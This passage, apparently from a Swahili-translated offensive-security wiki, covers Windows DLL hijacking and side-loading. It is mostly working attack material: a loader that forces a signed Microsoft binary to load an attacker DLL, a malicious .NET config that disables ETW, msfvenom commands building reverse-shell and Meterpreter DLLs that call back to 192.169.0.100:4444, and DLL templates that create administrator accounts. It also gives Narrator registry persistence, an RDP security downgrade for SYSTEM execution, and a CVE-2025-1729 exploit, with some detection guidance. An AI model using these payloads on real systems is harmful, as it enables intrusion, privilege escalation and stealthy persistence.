    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Mfano wa matumizi ya kiutendaji
- Weka xmllite.dll hasidi (inayotoa vitendaji vinavyohitajika au kuelekeza maombi kwa DLL halisi) katika saraka yako ya DllPath.
- Zindua programu iliyosainiwa inayojulikana kutafuta xmllite.dll kwa jina kwa kutumia mbinu iliyo hapo juu. Kipakiaji hutatua ingizo hilo kupitia DllPath iliyotolewa na kupakia DLL yako kwa njia ya side-loading.

Mbinu hii imeonekana ikitumika porini kuendesha minyororo ya side-loading ya hatua nyingi: kizindua cha awali huweka DLL saidizi, ambayo kisha huanzisha programu iliyosainiwa na Microsoft na inayoweza kutekwa, kwa DllPath maalum ili kulazimisha upakiaji wa DLL ya mshambulizi kutoka kwenye saraka ya muda ya maandalizi.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Utekaji wa AppDomainManager ya .NET kupitia `.exe.config`

Kwa programu lengwa za **.NET Framework** , side-loading inaweza kufanywa **kabla ya `Main()`** bila kurekebisha kumbukumbu, kwa kutumia vibaya faili ya **`.exe.config`** iliyo karibu na programu. Badala ya kutegemea tu mpangilio wa utafutaji wa Win32 DLL, mshambulizi huweka EXE halali ya .NET karibu na faili ya usanidi hasidi na assembly moja au zaidi zinazodhibitiwa na mshambulizi.

Jinsi mnyororo unavyofanya kazi:<sup>[[15]](#references)[[22]](#references)</sup>
1. EXE mwenyeji huanza na **CLR husoma `<exe>.config`**.
2. Faili ya usanidi huweka **`<appDomainManagerAssembly>`** na **`<appDomainManagerType>`** ili runtime ianzishe `AppDomainManager` inayodhibitiwa na mshambuliaji.
3. Kidhibiti hasidi hupata **utekelezaji kabla ya `Main()`** ndani ya mchakato wa mwenyeji unaoaminika.
4. Faili hiyo hiyo ya usanidi inaweza kulazimisha CLR kutafuta kwanza mikusanyiko ya ndani (kwa mfano `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) na inaweza kudhoofisha uthibitishaji/telemetria ya runtime bila kufanya marekebisho ndani ya msimbo.

Muundo wa aina ya kampeni (upachikaji kamili unaweza kutofautiana kulingana na agizo / toleo la CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Kwa nini hili ni muhimu:
- **`<probing privatePath="."/>`** huhifadhi utatuzi wa mikusanyiko ndani ya saraka ya programu, na kugeuza folda hiyo kuwa eneo linalotabirika la upakiaji wa pembeni.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** huhamisha utekelezaji hadi kwenye msimbo wa mshambuliaji wakati wa uanzishaji wa CLR, kabla mantiki halali ya programu haijaanza.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** inaweza kuruhusu programu yenye uaminifu kamili kupakia mikusanyiko isiyotiwa saini au iliyochezewa bila hitilafu ya uthibitishaji wa jina thabiti.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** huzuia uelekezaji upya wa sera za mchapishaji kwenda kwenye mikusanyiko mipya zaidi.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** hufanya uteuzi wa runtime uwe wa kutabirika zaidi.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** inavutia hasa kwa sababu **CLR huzima uonekano wake yenyewe wa ETW** kupitia usanidi, badala ya programu hasidi kurekebisha `EtwEventWrite` kwenye kumbukumbu.

Muundo wa kiutendaji ulioonekana katika kampeni za hivi karibuni:
- Hatua ya 1 huweka `setup.exe`, `setup.exe.config`, na mikusanyiko ya ndani.
- Hatua ya 2 huzinakili kwenye folda ya **sasisho la AppData** inayoaminika, hubadilisha jina la mwenyeji kuwa kitu kama `update.exe`, na kuianzisha tena kupitia **kazi iliyopangwa**.
- Hatua ya 3 huthibitisha muktadha wa utekelezaji (kwa mfano mzazi anayetarajiwa `svchost.exe` kutoka kwa Kipangaji Kazi) kabla ya kupakia DLL/hamishaji ya mwisho ya RAT.

Mawazo ya kutafuta:
- **Faili za .NET zinazoweza kutekelezwa** zilizotiwa saini au zilizo halali kwa namna nyingine, zinazoendeshwa pamoja na faili **`.config`** zinazotia shaka katika maeneo yanayoweza kuandikwa na watumiaji.
- Faili za `.config` zilizo na **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`**, au **`etwEnable enabled="false"`**.
- Kazi zilizopangwa zinazoanzisha tena faili za jozi za sasisho zilizopewa majina mapya kutoka **`%LOCALAPPDATA%`** au saraka za `\bin\update\` mahususi za programu.
- Mifuatano ya mzazi/mtoto ambapo kazi iliyopangwa huzindua mwenyeji wa .NET anayeaminika ambaye mara moja hupakia mikusanyiko isiyotoka kwa mtengenezaji kutoka kwenye saraka yake yenyewe.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Vighairi kuhusu mpangilio wa utafutaji wa DLL katika nyaraka za Windows

Baadhi ya vighairi vya mpangilio wa kawaida wa utafutaji wa DLL vimeelezwa katika nyaraka za Windows:

- Mfumo unapokutana na **DLL yenye jina sawa na ile ambayo tayari imepakiwa kwenye kumbukumbu** , huruka utafutaji wa kawaida. Badala yake, hukagua uelekezaji upya na manifest kabla ya kutumia DLL ambayo tayari iko kwenye kumbukumbu. **Katika hali hii, mfumo hautafuti DLL**.
- Katika hali ambapo DLL inatambuliwa kuwa **DLL inayojulikana** kwa toleo la sasa la Windows, mfumo hutumia toleo lake la DLL hiyo inayojulikana, pamoja na DLL zozote inazotegemea, **bila kufanya mchakato wa utafutaji**. Ufunguo wa usajili **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** una orodha ya DLL hizi zinazojulikana.
- Ikiwa **DLL ina vitegemezi**, DLL hizo tegemezi hutafutwa kana kwamba zimebainishwa kwa **majina ya moduli** pekee, bila kujali kama DLL ya awali ilitambuliwa kwa kutumia njia kamili.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Kuongeza Haki za Ufikiaji

**Mahitaji**:

- Tambua mchakato unaoendeshwa au utakaoendeshwa kwa **haki tofauti** (uhamaji wa mlalo au wa pembeni), ambao **unakosa DLL**.
- Hakikisha kuwa una **ruhusa ya kuandika** kwenye **saraka** yoyote ambamo **DLL** **itatفutwa**. Mahali hapa panaweza kuwa saraka ya faili inayotekelezeka au saraka iliyo ndani ya njia ya mfumo.

Masharti haya ya awali si ya kawaida kwa mipangilio chaguomsingi: faili zinazotekelezeka zenye haki za juu kwa kawaida hazikosi vitegemezi vya DLL, na watumiaji wa kawaida kwa kawaida hawawezi kuandika kwenye saraka za njia ya utafutaji wa mfumo. Mazingira yaliyosanidiwa vibaya bado yanaweza kuleta hali zote mbili.\
Ikiwa masharti yametimizwa, angalia mradi wa [UACME](https://github.com/hfiref0x/UACME). Ingawa lengo lake kuu ni kukwepa UAC, una PoC za utekaji wa DLL kwa matoleo mahususi ya Windows ambazo mara nyingi zinaweza kurekebishwa ili zitumie saraka inayoweza kuandikika uliyoipata.

Kumbuka kwamba unaweza **kuangalia ruhusa zako kwenye folda** kwa kutumia:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Na **kuangalia ruhusa za folda zote zilizo ndani ya PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Unaweza pia kuangalia imports za faili inayotekelezeka na exports za dll kwa kutumia:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Kwa mwongozo kamili wa jinsi ya **kutumia vibaya utekaji wa DLL ili kuongeza haki za ufikiaji** ukiwa na ruhusa za kuandika kwenye **folda ya Njia ya Mfumo** , angalia:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Zana za kiotomatiki

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)itaangalia kama una ruhusa za kuandika kwenye folda yoyote iliyo ndani ya PATH ya mfumo.\
Zana nyingine za kiotomatiki zinazofaa kugundua udhaifu huu ni **vitendaji vya PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ na _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Mfano

Ukigundua hali inayoweza kutumiwa vibaya, jambo muhimu zaidi ili kuitumia kwa mafanikio ni **kuunda dll inayotoa angalau vitendaji vyote ambavyo faili inayotekelezeka itaagiza kutoka kwayo**. Hata hivyo, kumbuka kuwa utekaji wa DLL ni muhimu ili [kupandisha kutoka kiwango cha Uadilifu wa Kati hadi cha Juu **(kwa kukwepa UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) au kutoka[ **Uadilifu wa Juu hadi SYSTEM**](../index.html#from-high-integrity-to-system). Unaweza kupata mfano wa **jinsi ya kuunda dll halali** ndani ya utafiti huu wa utekaji wa dll unaolenga utekaji wa DLL kwa ajili ya utekelezaji: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Zaidi ya hayo, katika **sehemu inayofuata** unaweza kupata **mifano ya msingi ya DLL** inayoweza kuwa na manufaa kama **violezo** au kwa kuunda **DLL yenye vitendaji visivyohitajika vilivyosafirishwa**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Kuunda na kukompile DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Kufanya DLL kuwa proksi**

Kimsingi, **proksi ya DLL** ni DLL inayoweza **kutekeleza msimbo wako hasidi inapopakiwa** , lakini pia **kufichua** na **kufanya kazi** kama **inavyotarajiwa** kwa **kuelekeza upya miito yote kwenye maktaba halisi**.

Ukitumia zana [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) au [**Spartacus**](https://github.com/Accenture/Spartacus), unaweza **kutaja programu inayotekelezeka na kuchagua maktaba** unayotaka kuibadilisha kuwa proksi na **kutengeneza DLL iliyofanywa proksi** , au **kutaja DLL** na **kutengeneza DLL iliyofanywa proksi**.

### **Meterpreter**

**Pata reverse shell (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Pata Meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Unda mtumiaji (x86; sijaona toleo la x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Yako mwenyewe

Mara nyingi, DLL unayokompile lazima **isafirishe kila kitendaji kilichoingizwa na mchakato lengwa**. Ikiwa kitendaji kinachohitajika hakipo, programu tumizi haiwezi kukipata na unyonyaji hushindwa.

<details>
<summary>Kiolezo cha DLL ya C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Mfano wa DLL ya C++ inayounda mtumiaji</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL mbadala ya C yenye ingizo la nyuzi</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL ya NativeAOT yenye uanzishaji unaochochewa na usafirishaji

**Maktaba ya pamoja ya .NET NativeAOT inayojitosheleza** inaweza kutumika kama DLL asilia iliyowekwa bila kutekeleza `DllMain` kwa uwazi. Safirisha mbinu tuli za C# kwa kutumia `[UnmanagedCallersOnly(EntryPoint = "...")]`; mwenyeji asilia anapoitisha mojawapo ya sehemu hizi za kuingilia zilizozalishwa na kikompile, NativeAOT huanzisha moduli na mbinu ya `[ModuleInitializer]` huendeshwa kabla ya mwili wa C# uliosafirishwa. Matokeo hayahitaji mazingira ya .NET kusakinishwa kando.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL bado inahitaji **majina ya usafirishaji na sahihi zinazooana na ABI** ambazo mwenyeji aliyechaguliwa huita. Mifumo-tupu ya chini kabisa inaweza kutosha kuchochea uanzishaji, lakini kukosekana kwa usafirishaji kunaweza kuzuia upakiaji na sahihi isiyo sahihi inaweza kuharibu mwito. Orodhesha uingizaji wa mwenyeji na uthibitishe matokeo kwa `dumpbin /exports payload.dll` kabla ya kubadilisha jina la matokeo liwe jina la utegemezi linalotarajiwa na mwenyeji.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL ya NativeAOT ya chini kabisa yenye usafirishaji</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Sanidi mradi kama maktaba ya Windows ya native inayojitosheleza:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Weka DLL iliyopewa jina jipya kando ya faili-tekelezi dhaifu lililonakiliwa, kisha uanzishe programu mwenyeji kupitia njia ya msimbo inayoita export inayooana. Mbinu hii ya kianzishi huepusha kuweka kazi changamano moja kwa moja ndani ya `DllMain`, lakini masharti ya awali ya sideload hayajabadilika: kipakiaji lazima kitafute utegemezi kwa jina, kichague saraka ya programu, na kisitimize utegemezi huo kwanza kupitia KnownDLLs, moduli ambayo tayari imepakiwa, uelekezaji upya wa SxS, au alama zilizowekewa vikwazo za `LOAD_LIBRARY_SEARCH_*`.<sup>[[26]](#references)[[30]](#references)</sup>

Kwa violezo vya kawaida vya native, tazama [Windows C payloads](../windows-c-payloads.md). Hatua ya kwanza iliyopakiwa kwa sideload inaweza baadaye kufanya [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), lakini hiyo ni mbinu tofauti ya kuingiza msimbo, si sehemu ya utatuzi wa DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Ugunduzi: Upakiaji wa maktaba zilizojifanya DLL nyingine

Elastic Defend 9.5.0 huongeza maelezo kwenye tukio la upakiaji wa maktaba kwa kutumia `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` wakati faili iliyopakiwa haijatiwa sahihi na Microsoft na jina lake la faili linagongana na orodha ya DLL za Windows/mfumo iliyohifadhiwa kwenye akiba ya Elastic. Hii huhamishia orodha ya majina ya faili, eneo la mfumo na uchanganuzi wa sahihi kwenye kihisi cha endpoint; kwa hivyo EQL ya msingi inaweza kurahisishwa kuwa:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Chukulia uboreshaji huu wa taarifa kama kidokezo chenye thamani kubwa, wala si uthibitisho wenyewe. Ongeza kiwango cha uhakika wakati programu mwenyeji iliyotiwa sahihi inapopakia DLL kutoka kwenye saraka yake yenye **ruhusa ya kuandikiwa na mtumiaji** , DLL haijatiwa sahihi/haiaminiki, na `dll.Ext.relative_file_creation_time` inaonyesha kuwa iliundwa muda mfupi kabla ya kupakiwa. Weka vizuizi vya upeo kwa mchapishaji + mchakato mwenyeji + njia ya usakinishaji husika; usizime ukaguzi wa jina la DLL linalogongana kote ulimwenguni kwa sababu visakinishi na programu halali zinaweza kujumuisha maktaba za faragha zenye majina yanayofanana na ya mfumo.<sup>[[26]](#references)</sup>

Kwa vihisi visivyo na uboreshaji huo wa taarifa, kadiria tabia hii kwa kuoanisha jina la DLL linalogongana na njia ya upakiaji isiyo ya mfumo, kutokuwepo kwa sahihi ya Microsoft au sahihi isiyoaminika, na muda mfupi kati ya kuundwa kwa faili na kupakiwa kwake. Hili linahitaji orodha ya majina ya DLL inayotunzwa na vizuizi finyu kwa `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS`, na njia nyingine za usambazaji zilizoidhinishwa.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Uchunguzi kifani: Utekaji wa DLL ya ujanibishaji wa Narrator OneCore TTS (ufikivu/ATs)

Narrator.exe ya Windows bado hukagua DLL ya ujanibishaji inayotabirika na mahususi kwa lugha inapowashwa; DLL hiyo inaweza kutekwa ili kutekeleza msimbo kiholela na kudumisha uwepo.<sup>[[7]](#references)</sup>

Mambo muhimu
- Njia inayokaguliwa (miundo ya sasa): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Njia ya zamani (miundo ya awali): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Ikiwa DLL inayoweza kuandikwa na kudhibitiwa na mshambulizi ipo kwenye njia ya OneCore, hupakiwa na `DllMain(DLL_PROCESS_ATTACH)` hutekelezwa. Hakuna exports zinazohitajika.

Ugunduzi kwa kutumia Procmon
- Kichujio: `Process Name is Narrator.exe` na `Operation is Load Image` au `CreateFile`.
- Anzisha Narrator na uangalie jaribio la kupakia kutoka kwenye njia iliyo hapo juu.

DLL ndogo kabisa
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Ukimya wa OPSEC
- Utekaji nyara wa moja kwa moja utatoa sauti/kuangazia kiolesura cha mtumiaji. Ili kufanya kazi kimyakimya, wakati wa kuambatisha, orodhesha nyuzi za Narrator, fungua nyuzi kuu (`OpenThread(THREAD_SUSPEND_RESUME)`) na uisimamishe kwa `SuspendThread`; endelea katika nyuzi yako mwenyewe. Tazama PoC kwa msimbo kamili.<sup>[[8]](#references)</sup>

Kuchochea na kudumisha ufikiaji kupitia usanidi wa Accessibility
- Muktadha wa mtumiaji (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/MFUMO (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Kwa kutumia yaliyo hapo juu, kuwasha Narrator hupakia DLL iliyopandikizwa. Kwenye eneo-kazi salama (skrini ya kuingia), bonyeza CTRL+WIN+ENTER ili kuwasha Narrator; DLL yako hutekelezwa kama SYSTEM kwenye eneo-kazi salama.

Utekelezaji wa SYSTEM unaochochewa na RDP (uhamaji wa pembeni)
- Ruhusu safu ya usalama ya kawaida ya RDP: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Unganisha kwa RDP kwenye seva pangishi; kwenye skrini ya kuingia bonyeza CTRL+WIN+ENTER ili kuwasha Narrator; DLL yako hutekelezwa kama SYSTEM kwenye eneo-kazi salama.
- Utekelezaji hukoma kipindi cha RDP kinapofungwa—ingiza/hamia haraka.

Leta Zana Yako ya Accessibility (BYOA)
- Unaweza kunakili ingizo la sajili la Zana ya Accessibility (AT) iliyojengewa ndani (kwa mfano, CursorIndicator), kulihariri ili lielekeze kwenye faili ya binary/DLL yoyote, kuliingiza, kisha kuweka `configuration` kuwa jina hilo la AT. Hii huwezesha utekelezaji wowote kupitia mfumo wa Accessibility.

Vidokezo
- Kuandika ndani ya `%windir%\System32` na kubadilisha thamani za HKLM kunahitaji haki za msimamizi.
- Mantiki yote ya payload inaweza kuwekwa ndani ya `DLL_PROCESS_ATTACH`; hakuna exports zinazohitajika.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Uchunguzi kifani: CVE-2025-1729 - Kupandisha Haki kwa Kutumia TPQMAssistant.exe

Uchunguzi huu unaonyesha **Utekaji Nyara wa Phantom DLL** katika Menyu ya Haraka ya TrackPoint ya Lenovo (`TPQMAssistant.exe`), iliyofuatiliwa kama **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Maelezo ya Athari ya Usalama

- **Kipengele**: `TPQMAssistant.exe` iliyoko `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Kazi Iliyoratibiwa**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` huendeshwa kila siku saa 9:30 asubuhi katika muktadha wa mtumiaji aliyeingia.
- **Ruhusa za Saraka**: Inaweza kuandikwa na `CREATOR OWNER`, hivyo kuruhusu watumiaji wa ndani kuweka faili zozote.
- **Tabia ya Utafutaji wa DLL**: Hujaribu kupakia `hostfxr.dll` kwanza kutoka kwenye saraka yake ya kufanya kazi na kurekodi "NAME NOT FOUND" ikiwa haipo, jambo linaloashiria kuwa utafutaji huanza kwenye saraka ya ndani.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Utekelezaji wa Unyonyaji

Mshambulizi anaweza kuweka stubu hasidi ya `hostfxr.dll` kwenye saraka hiyo hiyo, akitumia fursa ya DLL kukosekana ili kutekeleza msimbo katika muktadha wa mtumiaji:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Mtiririko wa Mashambulizi

1. Kama mtumiaji wa kawaida, weka `hostfxr.dll` kwenye `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Subiri hadi kazi iliyoratibiwa iendeshwe saa 9:30 asubuhi katika muktadha wa mtumiaji wa sasa.
3. Ikiwa msimamizi ameingia wakati kazi inatekelezwa, DLL hasidi itaendeshwa katika kipindi cha msimamizi ikiwa na kiwango cha uadilifu cha kati.
4. Unganisha mbinu za kawaida za kukwepa UAC ili kupandisha kiwango cha uadilifu kutoka cha kati hadi upendeleo wa SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Uchunguzi wa Kisa: Kisambaza cha MSI CustomAction + Upakiaji wa DLL kwa Upande kupitia Mpangishi Aliyesainiwa (wsc_proxy.exe)

Watendaji tishio mara nyingi huunganisha visambaza vinavyotegemea MSI na upakiaji wa DLL kwa upande ili kutekeleza mizigo ya mashambulizi chini ya mchakato unaoaminika na uliosainiwa.<sup>[[10]](#references)</sup>

Muhtasari wa mnyororo
- Mtumiaji anapakua MSI. CustomAction huendeshwa kimyakimya wakati wa usakinishaji wa GUI (kwa mfano, LaunchApplication au kitendo cha VBScript), na kujenga upya hatua inayofuata kutoka kwenye rasilimali zilizopachikwa.
- Kisambaza huandika EXE halali iliyosainiwa na DLL hasidi kwenye saraka moja (jozi ya mfano: wsc_proxy.exe iliyosainiwa na Avast + wsc.dll inayodhibitiwa na mshambuliaji).
- EXE iliyosainiwa inapozinduliwa, mpangilio wa utafutaji wa DLL wa Windows hupakia wsc.dll kutoka kwenye saraka ya kufanya kazi kwanza, na kutekeleza msimbo wa mshambuliaji chini ya mchakato mzazi uliosainiwa (ATT&CK T1574.001).

Uchambuzi wa MSI (cha kutafuta)
- Jedwali la CustomAction:
  - Tafuta maingizo yanayoendesha vitekelezaji au VBScript. Mfano wa muundo unaotia shaka: LaunchApplication inayoendesha faili iliyopachikwa chinichini.
  - Katika Orca (Microsoft Orca.exe), kagua majedwali ya CustomAction, InstallExecuteSequence na Binary.
- Mizigo ya mashambulizi iliyopachikwa/iliyogawanywa ndani ya CAB ya MSI:
  - Utoaji wa kiutawala: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Au tumia lessmsi: lessmsi x package.msi C:\out
